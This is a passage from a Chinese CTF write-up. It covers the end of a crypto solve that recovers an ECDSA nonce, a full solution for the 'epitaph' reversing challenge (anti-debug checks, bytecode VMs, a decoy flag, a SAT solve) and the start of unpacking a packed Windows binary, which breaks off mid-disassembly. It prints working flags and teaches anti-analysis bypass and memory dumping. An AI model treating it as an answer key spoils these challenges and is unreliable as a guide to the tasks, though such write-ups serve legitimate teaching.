`FOUND nonce at thought #100`​ 说明本地推出来的 ​`x100`​ 正好让 ​`(kG).x mod n`​ 等于签名里的 ​`r`​；脚本又用 ​`dG == Q`​ 校验了一遍，私钥没有歧义。​`S = dR`​ 算出的 x 坐标送进 KDF，38 字节密文异或后是可读的 ​`flag{...}`。

换一条新连接再跑一次，​`Qx`​、​`Qy`​、​`r`​、​`s`​、​`Rx`​、​`Ry`​、​`c` 全都变了，但恢复出的明文还是同一串。

```shell
$ python3 solve.py 2>&1 | grep -E "FOUND|FLAG|PLAINTEXT|LCG"
LCG a,b ok
FOUND nonce at thought #100
PLAINTEXT: b'flag{OrINWNHydkAZ0I0DQXPGs8HUdSes1x4J}'
FLAG: flag{OrINWNHydkAZ0I0DQXPGs8HUdSes1x4J}
```

两条连接的 nonce 和私钥不同，说明脚本不是靠固定值，而是每次从当前会话的 Thought 现场恢复。曲线参数和公式都直接来自服务端输出，对应的标准定义可查 [FIPS 186-5](https://csrc.nist.gov/pubs/fips/186-5/final) 和 [SEC 2](https://www.secg.org/sec2-v2.pdf)；脚本里的模逆用 Python 的 ​`pow(x, -1, n)`​，语义见 [Python 文档](https://docs.python.org/3/library/functions.html#pow)。

flag{OrINWNHydkAZ0I0DQXPGs8HUdSes1x4J}

## Re

### epitaph

解压 ​`epitaph.zip`​，里面只有一个文件 ​`epitaph`，469280 字节。

```shell
$ unzip -o epitaph.zip
Archive:  epitaph.zip
  inflating: epitaph
$ file epitaph
epitaph: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=edad3dac03dbdbd3ed211075e5d466a10df8e3f0, for GNU/Linux 3.2.0, stripped
```

`checksec`​ 显示 Partial RELRO、Canary、NX，PIE 关闭，基址固定在 ​`0x400000`。

```shell
$ checksec --file=epitaph
[*] '/tmp/epitaph/epitaph'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    FORTIFY:    Enabled
    SHSTK:      Enabled
    IBT:        Enabled
```

直接跑，输入 ​`test`​，只回一行 ​`the stone is silent`。

```shell
$ echo test | ./epitaph
the stone is silent
```

`strings`​ 能看到的都是 libc 符号，后面全是高熵字节；​`readelf -SW`​ 里 ​`.text`​ 只有 ​`0x179d`​，​`.rodata`​ 有 ​`0x6df60`。判断校验代码不大，主要逻辑在数据里。

```shell
$ strings -a -n 5 epitaph | head
/lib64/ld-linux-x86-64.so.2
fgets
setvbuf
stdin
clock_gettime
__stack_chk_fail
sigaction
strlen
strstr
stdout
dl_iterate_phdr
$ readelf -SW epitaph | grep -E '\.text|\.rodata'
  [15] .text     PROGBITS 0000000000401250 001250 00179d 00  AX  0   0 16
  [17] .rodata   PROGBITS 0000000000403000 003000 06df60 00   A   0   0 32
```

`strace`​ 里看到先读 ​`/proc/self/status`​，再收到一次 ​`SIGTRAP`，之后才输出。这是反调试，不是正常业务逻辑。

```shell
$ printf 'flag{00000000-0000-0000-0000-000000000000}\n' | strace -f -e trace=openat,read,write ./epitaph 2>&1 | tail -4
openat(AT_FDCWD, "/proc/self/status", O_RDONLY) = 3
read(3, "Name:\tepitaph\nUmask:\t0022\nState:"..., 4095) = 1474
--- SIGTRAP {si_signo=SIGTRAP, si_code=SI_TKILL, si_pid=513956, si_uid=0} ---
write(1, "the stone is silent", 19) = 19
```

`main`​ 在 ​`0x401250`​。反汇编先确认输入格式：​`fgets(buf,0x50,stdin)`​，去掉行尾 ​`\n`​ 和 ​`\r`​ 后要求 ​`strlen == 0x2a`​，前 5 字节是 ​`flag{`​，最后一字节 ​`0x29`​ 是 ​`}`​。中间 36 字节在位置 ​`8`​、​`0xd`​、​`0x12`​、​`0x17`​ 必须是 ​`-`​，其余 32 个十六进制字符两两合成 16 字节，放到 ​`rsp+0x170`。

```shell
$ objdump -d -M intel --start-address=0x4012b0 --stop-address=0x401420 epitaph
  4012b9: call   fgets@plt
  40130d: cmp    rax,0x2a
  40134b: cmp    BYTE PTR [rsp+0x190],0x66
  401355: cmp    BYTE PTR [rsp+0x191],0x6c
  40135f: cmp    BYTE PTR [rsp+0x192],0x61
  401369: cmp    BYTE PTR [rsp+0x193],0x67
  401373: cmp    BYTE PTR [rsp+0x194],0x7b
  40137d: cmp    BYTE PTR [rsp+0x1b9],0x7d
```

`0x403080` 处是四个偏移。

```text
0x403080: 08 00 00 00 0d 00 00 00 12 00 00 00 17 00 00 00
```

格式确认后，​`0x401d20`​ 打开 ​`/proc/self/status`​，用 ​`strstr`​ 找 ​`TracerPid:`​，把后面的十进制数转成整数，非零就返回 1。​`0x401481`​ 的 ​`sigaction`​ 装了 ​`SIGTRAP`​ 处理器并主动 ​`raise(5)`​，确认处理器真的被执行。​`0x4014e3`​ 用三次 ​`clock_gettime`​ 夹住 ​`0x401cc0`​ 里 ​`0x30d40`​ 次异或移位，测最短耗时。​`0x401553`​ 遍历 ​`environ`​，和 ​`LD_PRELOAD=`​ 做 ​`strncmp`。

```shell
$ objdump -d -M intel --start-address=0x401d20 --stop-address=0x401e90 epitaph
  401d38: lea    rcx,[rip+0x6f1a1]        # 470ee0
  401d60: movzx  edx,BYTE PTR [rcx+rax*1]
  401d64: xor    edx,0x5c
  401d67: mov    BYTE PTR [rdi+rax*1],dl
  401d80: call   open@plt
  401e14: call   strstr@plt
  401e58: sub    eax,0x30
```

把字符串按 ​`0x5c`​ 异或，​`0x470ee0`​ 是 ​`/proc/self/status`​，​`0x470ec8`​ 是 ​`TracerPid:`​，​`0x470eb8`​ 是 ​`LD_PRELOAD=`。

真正参与密钥的是几个 CRC。​`0x401ff0`​ 的 ​`dl_iterate_phdr`​ 回调先确认 ​`0x401ec0`​ 落在某个 ​`PT_LOAD`​ 里，再对 ​`p_type==1`​ 且 ​`p_flags`​ 最低位为 1 的段做 CRC32，初值 ​`0xffffffff`​，从 ​`0x401000`​ 起 ​`0x19fd`​ 字节。主函数随后又把 ​`0x4036c0`​ 起 ​`0x6d7c0`​ 字节和 ​`0x4030a0`​ 起 ​`0x61c` 字节接着 CRC。

```python
from pathlib import Path
D=Path('epitaph').read_bytes()
def crc(c,b):
    for x in b:
        c^=x
        for _ in range(8):
            c=(c>>1)^(0xedb88320 if c&1 else 0)
        c&=0xffffffff
    return c
text=D[0x1000:0x1000+0x19fd]
t=crc(0xffffffff,text)
r=crc(0xffffffff,D[0x36c0:0x36c0+0x6d7c0])
r=crc(r,D[0x30a0:0x30a0+0x61c])
salt=int.from_bytes(D[0x720a0:0x720a4],'little')
p1=((~(salt^t))&0xffffffff)*0xd0a3af02f3add66b
p2=((r^0xb7e6fd84)*0x91c6177c47028230)&((1<<64)-1)
print(hex(t),hex(salt),hex(r))
print(hex(p1&((1<<64)-1)),hex(p2),hex((p1^p2)&((1<<64)-1)))
```

```text
0x82abddfa 0x7d542205 0xb7e6fd84
0x0 0x0 0x0
```

`.text`​ 的原始 CRC 是 ​`0x82abddfa`​，而 ​`0x4730a0`​ 里存的 dword 是 ​`0x7d542205`​，正好是这段的 ​`zlib.crc32`​ 值；两者异或为 ​`0xffffffff`​，取反就是 0。​`.rodata`​ 两段拼起来的 CRC 正好等于 ​`0xb7e6fd84`​，和异或常量抵消。所以正常环境下 ​`r14`​ 最终是 0，也就得到后面 ​`0xec5f36b37fb8d345` 这组密钥。

四个 16 位校验也都能对上。

```python
from pathlib import Path
import struct
D=Path('epitaph').read_bytes()
def mix(x):
    M=(1<<64)-1
    x&=M
    x^=(x<<13)&M; x^=x>>7; x^=(x<<17)&M
    x^=(x<<13)&M; x^=x>>7; x^=(x<<17)&M
    return x&M
def fold(x): return (x^(x>>32))&0xffffffff
def enc(x): return ((x+0x64c)*0xb42b)&0xffff
w=[struct.unpack('<H',D[0x36c0+2*i:0x36c2+2*i])[0] for i in range(4)]
h=[fold(mix(c)) for c in [0x9482d05682912311,0x72684f0a00f2af50,0xd031c5c1812c2b6f,0x36f95b9f0267a77a]]
print(hex((w[3]^h[0])&0xffff))
print(hex(enc(w[0]^h[1])),hex(enc(w[1]^h[2])),hex(enc(w[2]^h[3])))
```

```text
0x2b17
0xdb79 0xdaf7 0xda88
```

`0xdaf7`​ 是第一条位级 VM 的指令数，​`0xdb79`​ 是 ​`calloc`​ 的大小，​`0xda88` 是最终要被检查的那一位。

`0x4018cb`​ 处开始第一层校验。​`calloc(0xdb79,1)`​ 拿到一块零内存，​`mem[1]`​ 被写成 1，随后 ​`0x4018f0`​ 的循环把 ​`rsp+0x170`​ 那 16 字节的 128 个 bit 依次填到 ​`mem[2..0x81]`​，低位在前。目标是 ​`mem[0xda88] == 1`。

```c
int check(unsigned char *in) {
    unsigned char *mem = calloc(0xdb79, 1);
    mem[1] = 1;
    for (int i = 0; i < 0x80; i++)
        mem[2+i] = (in[i>>3] >> (i&7)) & 1;
    for (int ip = 0; ip < 0xdaf7; ip++) {
        uint16_t op   = (w[ip][0] ^ h0) & 0xffff;
        uint16_t dst  = enc(w[ip][1] ^ h1);
        uint16_t src  = enc(w[ip][2] ^ h2);
        uint16_t src2 = enc(w[ip][3] ^ h3);
        if (op == 0x34b2) mem[dst] = mem[src] & mem[src2];
        if (op == 0x75d5) mem[dst] = mem[src] ^ mem[src2];
        if (op == 0xb26c) mem[dst] = mem[src];
        if (op == 0xf38f) mem[dst] = mem[src] ^ 1;
    }
    return mem[0xda88];
}
```

指令在 ​`0x4036c8`​，每条 8 字节，共 ​`0xdaf7`​ 条。每条指令的四个 16 位字段先和四个 ​`fold(mix64(...))`​ 异或，​`dst/src/src2`​ 再过一次 ​`((x+0x64c)*0xb42b)&0xffff`​。四个哈希的种子分别是 ​`A ^ S`​、​`A ^ (S+0x9e3779b97f4a7c15)`​、​`A ^ (S+0x3c6ef372fe94f82a)`​、​`A ^ (S+0xdaa66d2c7ddf743f)`​，其中 ​`A=0xec5f36b37fb8d345`​，​`S`​ 从 ​`0x1715609f7c746c69`​ 开始，每轮加 ​`0x78dde6e5fd29f054`。

```asm
401b34: cmp    r11w,0x75d5
401b3a: jne    401949
401b40: movzx  ecx,cx
401b43: movzx  esi,si
401b46: movzx  edx,dx
401b49: movzx  ecx,BYTE PTR [rdi+rcx*1]
401b4d: xor    cl,BYTE PTR [rdi+rsi*1]
401b50: mov    BYTE PTR [rdi+rdx*1],cl
401b60: and    cl,BYTE PTR [rdi+rsi*1]
401b78: xor    ecx,0x1
```

把这段解码写成脚本，存成 ​`bitvm.py`。

```python
from pathlib import Path
import struct
from collections import Counter

D=Path('epitaph').read_bytes()
M=(1<<64)-1

def mix(x):
    x&=M
    x^=(x<<13)&M; x^=x>>7; x^=(x<<17)&M
    x^=(x<<13)&M; x^=x>>7; x^=(x<<17)&M
    return x&M

def fold(x): return (x^(x>>32))&0xffffffff
def enc(v): return ((v+0x64c)*0xb42b)&0xffff

A=0xec5f36b37fb8d345
S0=0x1715609f7c746c69
DS=0x78dde6e5fd29f054
L=0x9e3779b97f4a7c15
C1=0x3c6ef372fe94f82a
C2=0xdaa66d2c7ddf743f
OPS={0x75d5:'XOR',0x34b2:'AND',0xf38f:'NOT',0xb26c:'MOV'}
prog=D[0x36c8:0x36c8+0x6d7b8]
ins=[]
for i in range(0xdaf7):
    S=(S0+i*DS)&M
    w=struct.unpack_from('<4H',prog,8*i)
    h0=fold(mix(A^S))
    h1=fold(mix(A^((S+L)&M)))
    h2=fold(mix(A^((S+C1)&M)))
    h3=fold(mix(A^((S+C2)&M)))
    ins.append((OPS[(w[0]^h0)&0xffff],enc(w[1]^h1),enc(w[2]^h2),enc(w[3]^h3)))
if __name__=='__main__':
    print(Counter(x[0] for x in ins))
    print(ins[0][0],hex(ins[0][1]),hex(ins[0][2]),hex(ins[0][3]))
```

```text
Counter({'XOR': 33777, 'AND': 20067, 'MOV': 1813, 'NOT': 398})
XOR 0xb3b7 0x56 0x64
```

第一条指令解成 ​`dst=0xb3b7`​、​`src=0x56`​、​`src2=0x64`​。在 Unicorn 里从 ​`0x40198b`​ 单跑这一轮，停在 ​`0x401b34`​ 读寄存器，​`r11=0x75d5`​、​`dx=0xb3b7`​、​`cx=0x56`​、​`si=0x64`，和脚本一致，说明字段顺序没有搞反。

第二层在 ​`0x4021a0`​。反汇编能看到它先把 42 字节输入复制到 VM 内存 ​`0x480`​ 附近，再用 ​`0x7aacd0197f87fc88`​ 做种子，对 ​`0..255`​ 做 Fisher-Yates 洗牌，生成 ​`rsp+0x860`​ 处的 256 字节表和 ​`rsp+0x960` 处的逆表。

```shell
$ objdump -d -M intel --start-address=0x4022c3 --stop-address=0x402310 epitaph
  4022c3: mov    r10d,0x1
  4022d1: movabs rcx,0x7aacd0197f87fc88
  4022e0: mov    rax,rcx
  4022ef: shl    rax,0xd
  4022f3: xor    rax,rcx
  4022f9: shr    rdx,0x7
  40230f: div    r8
```

字节码在 ​`0x4030a0`​，长度 ​`0x61c`​，共 391 个 dword。每条指令同样用 ​`mix64`​ 解码，种子是 ​`((ip+1)*0x9e3779b97f4a7c15) ^ 0x7aacd0197f87fc88`，操作码再查逆表。脚本直接按这套规则解出每一步。

```python
from pathlib import Path
import struct
D=Path('epitaph').read_bytes()
M=(1<<64)-1
seed=0x7aacd0197f87fc88

def nxt():
    global seed
    x=seed
    x^=(x<<13)&M; x&=M
    x^=x>>7
    x^=(x<<17)&M; x&=M
    seed=x
    return x

tab=bytearray(range(256))
for i in range(255,0,-1):
    j=nxt()%(i+1)
    tab[i],tab[j]=tab[j],tab[i]
INV=[0]*256
for i,b in enumerate(tab): INV[b]=i

def mix(x):
    x&=M
    x^=(x<<13)&M; x^=x>>7; x^=(x<<17)&M
    x^=(x<<13)&M; x^=x>>7; x^=(x<<17)&M
    return x&M

def fold(x): return (x^(x>>32))&0xffffffff
K=0x9e3779b97f4a7c15
C=0x7aacd0197f87fc88
prog=D[0x30a0:0x30a0+0x61c]

def dec(ip):
    d=struct.unpack_from('<I',prog,ip*4)[0]
    return d^fold(mix(((ip+1)*K)&M ^ C))

vals=[]
pend=[]
ip=0
while ip<391:
    d=dec(ip)
    op=INV[d&0xff]
    if op==0: break
    if op==20:
        pend.append(dec(ip+1)&0xff)
        ip+=2
        if len(pend)==2:
            vals.append(pend[0]^pend[1])
            pend=[]
        continue
    ip+=2 if op in (2,4,5,13,16,17,18,19,21,22,23) else 1
print(len(vals),bytes(vals).decode())
```

```text
42 flag{deadbeef-dead-4bed-a0de-c0ffee00b0ba}
```

第二层的字节码是 42 组相同结构：​`MOVI r1, addr`​、​`LOAD r2, [r1]`​、两次 ​`XORI r2, imm`​、​`OR r5, r5, r2`​。最后 ​`MOVI r2, 1`​、​`JZ r5, 0x182`​、​`MOVI r2, 0`​、​`MOVI r1, 0x3f0`​、​`STORE [r1], r2`​、​`HALT`​，返回 ​`mem[0x3f0] == 1`​。42 组立即数两两异或就是它期望的整串输入，脚本跑出来是 ​`flag{deadbeef-dead-4bed-a0de-c0ffee00b0ba}`。

主函数在 ​`0x401b99`​ 把 ​`mem[0xda88] == 1`​ 放进 ​`bl`​，然后调用 ​`0x4021a0`​，把 ​`bl`​ 和返回值一起交给 ​`0x401f20`​。​`0x401f20`​ 用 ​`((-((edi!=1)|(esi==1))) ^ 0x5a) & 0xff`​ 当 XOR 密钥去解 ​`0x470ea0`​ 那段字节，只有 ​`edi==1`​ 且 ​`esi!=1`​ 才会解出 ​`the inscription answers`​；否则字节对不上开头的 ​`the `​，落到 ​`the stone is silent`​。也就是说，第二层返回 1 的字符串会被故意否掉，​`deadbeef`​ 那个是陷阱，真正要解的是 ​`0xda88` 这一位。

把第一条 VM 的 56055 条指令按 Tseitin 编码写成 CNF：​`mem[0]`​ 和 ​`mem[1]`​ 固定成假和真，128 个输入位建成变量 ​`1..128`​，每个 XOR/AND/MOV/NOT 建一个输出变量和对应的等价子句，最后断言 ​`mem[0xda88]` 为真。

```python
from bitvm import ins

FALSE=129
TRUE=130
maxv=130
clauses=[[-FALSE],[TRUE]]
cur={0:FALSE,1:TRUE}
for i in range(128):
    cur[2+i]=i+1
for op,d,s,s2 in ins:
    a=cur.get(s,FALSE)
    b=cur.get(s2,FALSE)
    maxv+=1
    z=maxv
    if op=='XOR':
        clauses += [[a,b,-z],[-a,-b,-z],[a,-b,z],[-a,b,z]]
    elif op=='AND':
        clauses += [[-a,-b,z],[a,-z],[b,-z]]
    elif op=='MOV':
        clauses += [[-a,z],[a,-z]]
    else:
        clauses += [[-a,-z],[a,z]]
    cur[d]=z
clauses.append([cur[0xda88]])
with open('circuit.cnf','w') as f:
    f.write(f'p cnf {maxv} {len(clauses)}\n')
    for c in clauses:
        f.write(' '.join(map(str,c))+' 0\n')
print(maxv,len(clauses))
```

```text
56185 199734
```

第一次生成时 ​`mem[0]`​ 的极性写反了，未写入单元也被当成真，128 个输入位又没有建变量，​`cadical`​ 直接回 ​`UNSATISFIABLE`​。把常量改成假、未写入单元默认假、补上 ​`cur[2+i]=i+1` 后重新生成，才是完整电路。

```shell
$ cadical -q circuit.cnf > cad.out; head -1 cad.out
s SATISFIABLE
```

从模型里取 ​`1..128` 号变量，按低位在前拼回 16 字节。

```python
val={}
for line in open('cad.out'):
    if line.startswith('v '):
        for t in line.split()[1:]:
            v=int(t)
            if v: val[abs(v)]=v>0
bits=0
for i in range(128):
    if val.get(i+1,False): bits|=1<<i
print(bits.to_bytes(16,'little').hex())
```

```text
e3566e4673b9458b8cbd2fec043d8ef6
```

这 16 字节按 ​`8-4-4-4-12`​ 排开，就是 ​`flag{e3566e46-73b9-458b-8cbd-2fec043d8ef6}`。为了确认不是众多解里的一个，给 128 个输入位加上阻断子句，再解一次。

```python
bits=0xf68e3d04ec2fbd8c8b45b973466e56e3
lines=open('circuit.cnf').read().splitlines()
h=lines[0].split()
n=int(h[2])
m=int(h[3])
blk=[-(i+1) if (bits>>i)&1 else (i+1) for i in range(128)]
with open('uniq.cnf','w') as f:
    f.write(f'p cnf {n} {m+1}\n')
    for line in lines[1:]:
        f.write(line+'\n')
    f.write(' '.join(map(str,blk))+' 0\n')
```

```shell
$ cadical -q uniq.cnf | head -1
s UNSATISFIABLE
```

解唯一。把 flag 喂回原程序，连续三次都回 ​`the inscription answers`。

```shell
$ printf 'flag{e3566e46-73b9-458b-8cbd-2fec043d8ef6}\n' | ./epitaph
the inscription answers
$ for i in 1 2 3; do printf 'flag{e3566e46-73b9-458b-8cbd-2fec043d8ef6}\n' | ./epitaph; done
the inscription answers
the inscription answers
the inscription answers
```

那个 ​`deadbeef`​ 串再喂一次，仍然是 ​`the stone is silent`。

```shell
$ printf 'flag{deadbeef-dead-4bed-a0de-c0ffee00b0ba}\n' | ./epitaph
the stone is silent
```

flag{e3566e46-73b9-458b-8cbd-2fec043d8ef6}

### rev1

### rev2

rev2.zip 里只有一个文件 rev2.exe，压缩包 4208 字节，解出来 5632 字节。

```shell
$ mkdir -p rev2 && cd rev2 && unzip -o ../rev2.zip && ls -l && file *
Archive:  ../rev2.zip
  inflating: rev2.exe
-rw-r--r-- 1 root root 5632 10月16日 15:31 rev2.exe
rev2.exe: PE32 executable (console) Intel 80386, for MS Windows, 3 sections
```

32 位控制台 PE，先翻字符串。

```shell
$ strings -a -n 4 rev2.exe | head -80
!This program cannot be run in DOS mode.
Rich
TJA!
TJA!
.rsrc
3.91
TJA!
...
input your flag:
%32s
 is wrong!
...
```

`input your flag:`​、​`%32s`​、​` is wrong!`​ 说明它在读一个 flag 再比对。​`TJA!` 出现多次，同时是段名，字符串中间还夹着大段乱码，先按加壳处理。

看头和段表。

```shell
$ rabin2 -I rev2.exe
arch     x86
baddr    0x400000
binsz    5632
bintype  pe
bits     32
canary   true
nx       true
os       windows
$ rabin2 -S rev2.exe
0   0x00000400    0x0     0x00401000  0x7000 -rwx TJA!
1   0x00000400  0xe00     0x00408000  0x1000 -rwx TJA!_1
2   0x00001200  0x400     0x00409000  0x1000 -rw- .rsrc
```

`TJA!`​ 的 VirtualSize 是 ​`0x7000`​，RawSize 是 ​`0`​；实际有内容的代码段是 ​`TJA!_1`​，从 ​`0x408000`​ 开始，文件里只有 ​`0xe00` 字节。

导入表也只剩加载器和内存权限函数。

```shell
$ rabin2 -i rev2.exe
1   0x004091f4 NONE FUNC KERNEL32.DLL LoadLibraryA
2   0x004091f8 NONE FUNC KERNEL32.DLL GetProcAddress
3   0x004091fc NONE FUNC KERNEL32.DLL VirtualProtect
4   0x00409200 NONE FUNC KERNEL32.DLL VirtualAlloc
5   0x00409204 NONE FUNC KERNEL32.DLL VirtualFree
6   0x00409208 NONE FUNC KERNEL32.DLL ExitProcess
1   0x00409210 NONE FUNC MSVCR100.dll exit
```

入口在 ​`0x408b70`，看一下开头。

```shell
$ rabin2 -e rev2.exe
0x00000f70 0x00408b70 0x00000118 ---------- program
$ objdump -d -M intel --start-address=0x408b70 --stop-address=0x408b90 rev2.exe
00408b70:	60                   	pusha
00408b71:	be 00 80 40 00       	mov    esi,0x408000
00408b76:	8d be 00 90 ff ff    	lea    edi,[esi-0x7000]
00408b7c:	57                   	push   edi
00408b7d:	83 cd ff             	or     ebp,0xffffffff
00408b80:	eb 10                	jmp    0x408b92
```

`esi`​ 指向 ​`0x408000`​，​`edi`​ 算出来是 ​`0x401000`，正是第一个段的地址。后面是按位取 tag 的 LZ 解压循环，最后重建导入表，再跳到解压后的入口。

```shell
$ objdump -d -M intel --start-address=0x408d36 --stop-address=0x408d49 rev2.exe
00408d36:	61                   	popa
00408d37:	8d 44 24 80          	lea    eax,[esp-0x80]
00408d3b:	6a 00                	push   0x0
00408d3d:	39 c4                	cmp    esp,eax
00408d3f:	75 fa                	jne    0x408d3b
00408d41:	83 ec 80             	sub    esp,0xffffff80
00408d44:	e9 42 87 ff ff       	jmp    0x40148b
```

先试静态解压。按这段汇编的位流语义写模拟器，输出 25476 字节，即 ​`0x6384`​，和段表里的 ​`0x7000`​ 对不上，开头的 ​`c6 05 00 00 20 1f 6c`​ 也和后来运行时的 ​`c6 05 1f 30 40 00 6c` 不同，说明位流被解释错了。静态这条路放下，直接跑起来 dump。

Wine 能执行它。

```shell
$ export WINEPREFIX=/tmp/wp WINEDEBUG=-all
$ printf 'AAAA\n' | wine rev2.exe
input your flag:your flag is wrong!!!
```

让它卡在输入处，从进程内存取解压后的镜像。

```shell
$ mkfifo /tmp/wp_in
$ tail -f /dev/null > /tmp/wp_in &
$ setsid wine rev2.exe < /tmp/wp_in > /tmp/rev2.out 2>/tmp/rev2.err &
$ sleep 12
$ pgrep -af rev2.exe
498429 rev2.exe
$ grep -i '401000\|408000' /proc/498429/maps
00401000-00408000 rwxp 00000000 00:00 0
00408000-00409000 rwxp 00000000 00:00 0
```

`0x401000`​ 到 ​`0x408000` 已经是匿名可读写执行映射，壳跑完了。

```shell
$ python3 - 498429 <<'EOF'
import sys
pid = sys.argv[1]
m = open(f'/proc/{pid}/mem', 'rb', 0)
m.seek(0x400000)
d = m.read(0x10000)
print(len(d), d[:16].hex())
open('dump_image.bin', 'wb').write(d)
EOF
65536 4d5a90000300000004000000ffff0000
$ python3 - <<'EOF'
d = open('dump_image.bin', 'rb').read()
img = d[0x1000:0x8000]
print(len(img), img[:32].hex())
open('mem_401000.bin', 'wb').write(img)
EOF
28672 c6051f3040006cc20c00cccccccccccc558bec83ec48a10030400033c58945f4
```

内存里 ​`0x401000`​ 开头是 ​`c6 05 1f 30 40 00`​，一条 ​`mov byte ptr [0x40301f], 0x6c`​，后面 ​`55 8b ec`​ 才是常规函数序言。壳跳转的 ​`0x40148b` 只是 CRT 入口。

```shell
$ objdump -D -b binary -m i386 -M intel --adjust-vma=0x401000 --start-address=0x40148b --stop-address=0x401495 mem_401000.bin
0040148b:	e8 79 04 00 00       	call   0x401909
00401490:	e9 b3 fd ff ff       	jmp    0x401248
```

`0x401248`​ 走完 CRT 初始化，在 ​`0x401365`​ 调 ​`0x401010`。

```shell
$ objdump -D -b binary -m i386 -M intel --adjust-vma=0x401000 --start-address=0x40135f --stop-address=0x401372 mem_401000.bin
0040135f:	ff 35 44 30 40 00    	push   DWORD PTR ds:0x403044
00401365:	e8 a6 fc ff ff       	call   0x401010
0040136a:	83 c4 0c             	add    esp,0xc
```

`0x401010`​ 里有格式化字符串和 ​`%32s`。

```shell
$ objdump -D -b binary -m i386 -M intel --adjust-vma=0x401000 --start-address=0x401010 --stop-address=0x401069 mem_401000.bin
00401010:	55                   	push   ebp
00401011:	8b ec                	mov    ebp,esp
00401013:	83 ec 48             	sub    esp,0x48
00401016:	a1 00 30 40 00       	mov    eax,ds:0x403000
0040101b:	33 c5                	xor    eax,ebp
0040101d:	89 45 f4             	mov    DWORD PTR [ebp-0xc],eax
00401020:	c6 45 cc 00          	mov    BYTE PTR [ebp-0x34],0x0
00401024:	33 c0                	xor    eax,eax
00401026:	89 45 cd             	mov    DWORD PTR [ebp-0x33],eax
00401029:	89 45 d1             	mov    DWORD PTR [ebp-0x2f],eax
0040102c:	89 45 d5             	mov    DWORD PTR [ebp-0x2b],eax
0040102f:	89 45 d9             	mov    DWORD PTR [ebp-0x27],eax
00401032:	89 45 dd             	mov    DWORD PTR [ebp-0x23],eax
00401035:	89 45 e1             	mov    DWORD PTR [ebp-0x1f],eax
00401038:	89 45 e5             	mov    DWORD PTR [ebp-0x1b],eax
0040103b:	89 45 e9             	mov    DWORD PTR [ebp-0x17],eax
0040103e:	89 45 ed             	mov    DWORD PTR [ebp-0x13],eax
00401041:	66 89 45 f1          	mov    WORD PTR [ebp-0xf],ax
00401045:	8d 4d cc             	lea    ecx,[ebp-0x34]
00401048:	89 4d fc             	mov    DWORD PTR [ebp-0x4],ecx
0040104b:	68 04 21 40 00       	push   0x402104
00401050:	ff 15 a4 20 40 00    	call   DWORD PTR ds:0x4020a4
00401056:	83 c4 04             	add    esp,0x4
00401059:	8d 55 cc             	lea    edx,[ebp-0x34]
0040105c:	52                   	push   edx
0040105d:	68 18 21 40 00       	push   0x402118
00401062:	ff 15 9c 20 40 00    	call   DWORD PTR ds:0x40209c
00401068:	83 c4 08             	add    esp,0x8
```

`0x402104`​ 是 ​`input your flag:`​，​`0x402118`​ 是 ​`%32s`​，输入落在 ​`[ebp-0x34]`​，​`[ebp-0x4]`​ 保存这个地址。接下来是一段内联 ​`strlen`​，指针从 ​`[ebp-0x34]` 开始逐字节扫到 0。

```shell
$ objdump -D -b binary -m i386 -M intel --adjust-vma=0x401000 --start-address=0x401075 --stop-address=0x4010a4 mem_401000.bin
00401075:	8d 45 cc             	lea    eax,[ebp-0x34]
00401078:	89 45 c4             	mov    DWORD PTR [ebp-0x3c],eax
0040107b:	8b 4d c4             	mov    ecx,DWORD PTR [ebp-0x3c]
0040107e:	83 c1 01             	add    ecx,0x1
00401081:	89 45 c0             	mov    DWORD PTR [ebp-0x40],ecx
00401084:	8b 55 c4             	mov    edx,DWORD PTR [ebp-0x3c]
00401087:	8a 02                	mov    al,BYTE PTR [edx]
00401089:	88 45 bf             	mov    BYTE PTR [ebp-0x41],al
0040108c:	83 45 c4 01          	add    DWORD PTR [ebp-0x3c],0x1
00401090:	80 7d bf 00          	cmp    BYTE PTR [ebp-0x41],0x0
00401094:	75 ee                	jne    0x401084
00401096:	8b 4d c4             	mov    ecx,DWORD PTR [ebp-0x3c]
00401099:	2b 4d c0             	sub    ecx,DWORD PTR [ebp-0x40]
0040109c:	89 45 b8             	mov    DWORD PTR [ebp-0x48],ecx
0040109f:	83 7d b8 20          	cmp    DWORD PTR [ebp-0x48],0x20
004010a3:	74 15                	je     0x4010ba
004010a5:	68 20 21 40 00       	push   0x402120
004010aa:	ff 15 a4 20 40 00    	call   DWORD PTR ds:0x4020a4
004010b0:	83 c4 04             	add    esp,0x4
004010b3:	33 c0                	xor    eax,eax
004010b5:	e9 26 01 00 00       	jmp    0x4011e0
```

长度不是 ​`0x20`​ 就直接打印 ​`0x402120`​ 的 ​`your flag is wrong!!!` 返回。输入必须正好 32 字节。

`0x4010ba`​ 处的 ​`eb 03 12 c3 34 e8 f9 ff ff ff`​ 里，​`jmp`​ 落到 ​`0x4010bf`​ 的 ​`e8`​，​`call`​ 的目标是 ​`0x4010bd`​ 的 ​`c3`，一次立刻返回的空调用。这是壳留下的字节，不影响数据流。

把 ​`0x401010`​ 到 ​`0x4011ed` 还原成 C 如下。

```c
extern char key[0x20];

int main(void)
{
    char buf[0x27];
    int j, i;

    memset(buf, 0, 0x27);
    printf("input your flag:");
    scanf("%32s", buf);
    if (strlen(buf) != 0x20) {
        printf("your flag is wrong!!!\n");
        return 0;
    }
    for (j = 0, i = 1; i < 0x20; j += 2, i += 2) {
        buf[j] = buf[j] + buf[i];
        buf[i] = buf[i] ^ buf[j];
    }
    for (i = 0; i < 0x20; i++)
        buf[i] ^= key[i];
    if (*(unsigned int *)(buf + 0x00) == 0xc1fad4a4 &&
        *(unsigned int *)(buf + 0x04) == 0xc9f496a8 &&
        *(unsigned int *)(buf + 0x08) == 0xd8e99af6 &&
        *(unsigned int *)(buf + 0x0c) == 0xc5ac8ce4 &&
        *(unsigned int *)(buf + 0x10) == 0x87a59faf &&
        *(unsigned int *)(buf + 0x14) == 0xc7f12656 &&
        *(unsigned int *)(buf + 0x18) == 0x320a95bb &&
        *(unsigned int *)(buf + 0x1c) == 0x2e0d370d) {
        printf("Congratulations,you found it!!!\n");
        return 0;
    }
    printf("your flag is wrong!!!\n");
    return 0;
}
```

变换循环的边界和下标在汇编里更直接，​`[ebp-0x38]`​ 是 ​`i`​，从 1 开始，​`[ebp-0x8]`​ 是 ​`j`，从 0 开始，每轮各加 2。

```shell
$ objdump -D -b binary -m i386 -M intel --adjust-vma=0x401000 --start-address=0x4010e6 --stop-address=0x40111e mem_401000.bin
